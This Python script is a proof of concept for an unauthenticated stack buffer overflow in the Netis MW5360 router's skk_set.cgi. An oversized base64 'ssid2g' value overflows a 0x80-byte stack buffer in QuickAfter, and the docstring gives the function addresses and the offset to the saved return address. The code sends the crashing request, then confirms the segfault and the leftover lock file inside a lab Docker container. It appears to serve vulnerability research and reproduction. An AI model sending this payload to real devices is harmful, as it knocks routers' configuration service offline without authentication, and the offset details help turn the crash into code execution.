#!/usr/bin/env python3
"""VULN-mw5360-07 — Netis Systems MW5360 V1.0.1.7563 stack buffer overflow in
QuickAfter() via Base64decode of the `ssid2g` form value (CWE-121).

skk_set.cgi -> skk_set (0x419790) -> loop_set (0x4193b4) over CGI_SET_FUNC_MAP
(0x43b2a0, 20-byte entries {name, w1, w2, w3, w4}).  The `quick_set` entry is

    name = "quick_set"   w1 = QuickStop (0x416880)
    w2   = QuickAfter (0x416b34)   w3 = "/bin/script/bridge.sh" (0x427f6c)

loop_set calls w1(params, "quick_set"); when it returns 0 it calls
setTblList(params, entry) and then, since w2 and w3 are non-NULL, calls
w2(params, w3) — i.e. QuickAfter(params, "/bin/script/bridge.sh").

QuickAfter (0x416b34, frame 0xb8, saved $ra at $fp+0xb4):

    get_form_value(params, "ssid2g")                 0x416bf4
    Base64decode($fp+0x2c, value)                    0x416c18  <-- unbounded
    strcpy(0x43b8e0+0x62ca, $fp+0x2c)                0x416c38

The destination $fp+0x2c is a fixed 0x80-byte stack buffer (it is zeroed with
`memset($fp+0x2c, 0, 0x80)` at 0x416c70); `Base64decode` (libapmib.so,
0x193fc) decodes the whole source string into it without any length check and
then writes a trailing NUL.  A `ssid2g` value of 400 base64 chars decodes to
300 bytes — well past the buffer, up to the saved $ra 0x88 = 136 bytes above
$fp+0x2c.

Observed result of the trigger:
  * the request is answered HTTP 200 with an EMPTY body (the CGI dies before
    it can print ["SUCCESS"]);
  * /var/log/boa.log gains "./skk_set.cgi(segv_handler+0x40)[0x4071d0]" (the
    binary's own segv_handler caught the SIGSEGV);
  * the dead CGI leaves /tmp/lock_all.lock behind, so the next skk_set.cgi
    request returns ["LOCK"];
  * boa itself stays alive (GET /login.html -> 200).

Checks in this PoC (all must hold for PASS):
  1. baseline: boa.log has no segv_handler line;
  2. unauthenticated context: skk_get routerState reports login_flag=0
     (no Cookie ever sent);
  3. control: quick_set=1 with ssid2g = base64("abcdef") -> ["SUCCESS"] and
     adds no segv_handler line;
  4. trigger: quick_set=1 with ssid2g = base64(300 "B") -> not ["SUCCESS"]
     (HTTP 200, empty body);
  5. trigger: boa.log gains a "./skk_set.cgi(segv_handler+0x40)[0x4071d0]" line;
  6. post-crash state: next skk_set.cgi request returns ["LOCK"];
  7. boa is still serving /login.html.

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port (lab-only helper).

Usage:
    python3 poc/vuln-mw5360-07-stkof-quickset-ssid2g.py --target http://127.0.0.1:56245
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-07-stkof-quickset-ssid2g.py --target 127.0.0.1 --port 56245
"""
import argparse
import base64
import json
import os
import re
import subprocess
import sys
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_MARK = "skk_set.cgi(segv_handler"
OVE_N = 300


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        return r.returncode, ((r.stdout or b"") + (r.stderr or b"")).decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    # the quick_set path runs vendor shell scripts which write binary junk to
    # the log, so decode leniently
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def quick_set_post(base, ssid2g, timeout=10):
    params = {"quick_set": "1"}
    if ssid2g is not None:
        params["ssid2g"] = ssid2g
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline ---------------------------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0, f"segv_count={n0}")

    # --- 2. unauthenticated context -----------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. control: short ssid2g -> SUCCESS, no crash ----------------------
    ctl = base64.b64encode(b"abcdef").decode()
    st, body = quick_set_post(base, ctl)
    checks.add("control: quick_set=1 & ssid2g=base64('abcdef') -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:80]!r}")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: short ssid2g adds no segv_handler to boa.log", n1 == n0,
               f"segv_count {n0}->{n1}")

    # --- 4. trigger: ssid2g = base64(300 bytes) overflows the 0x80 buffer ----
    big = base64.b64encode(b"B" * OVE_N).decode()
    st, body = quick_set_post(base, big)
    checks.add("trigger: ssid2g=base64(300 bytes) does not return [\"SUCCESS\"] (CGI dies mid-request)",
               not (st == 200 and '"SUCCESS"' in body), f"HTTP {st} body={body[:80]!r}")

    # --- 5. trigger evidence: segv_handler line ------------------------------
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    tail = " | ".join([l for l in log2.splitlines() if l.strip()][-2:])
    checks.add("trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV)",
               n2 > n1 and SEGV_MARK in log2, f"segv_count {n1}->{n2} tail={tail[:200]}")

    # --- 6. post-crash state: lock file left behind -------------------------
    st, body = quick_set_post(base, None)
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in body, f"HTTP {st} body={body[:80]!r}")

    # --- 7. boa is still alive ------------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200, f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi quick_set=1&ssid2g=<400 b64 chars> "
          "crashed netis.cgi in QuickAfter (Base64decode into 0x80 stack buffer): HTTP 200 "
          "empty body, boa.log gained './skk_set.cgi(segv_handler+0x40)[0x4071d0]', "
          f"next request -> [\"LOCK\"]; control ssid2g=base64('abcdef') -> [\"SUCCESS\"] and "
          f"no segv; login_flag={lf}")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
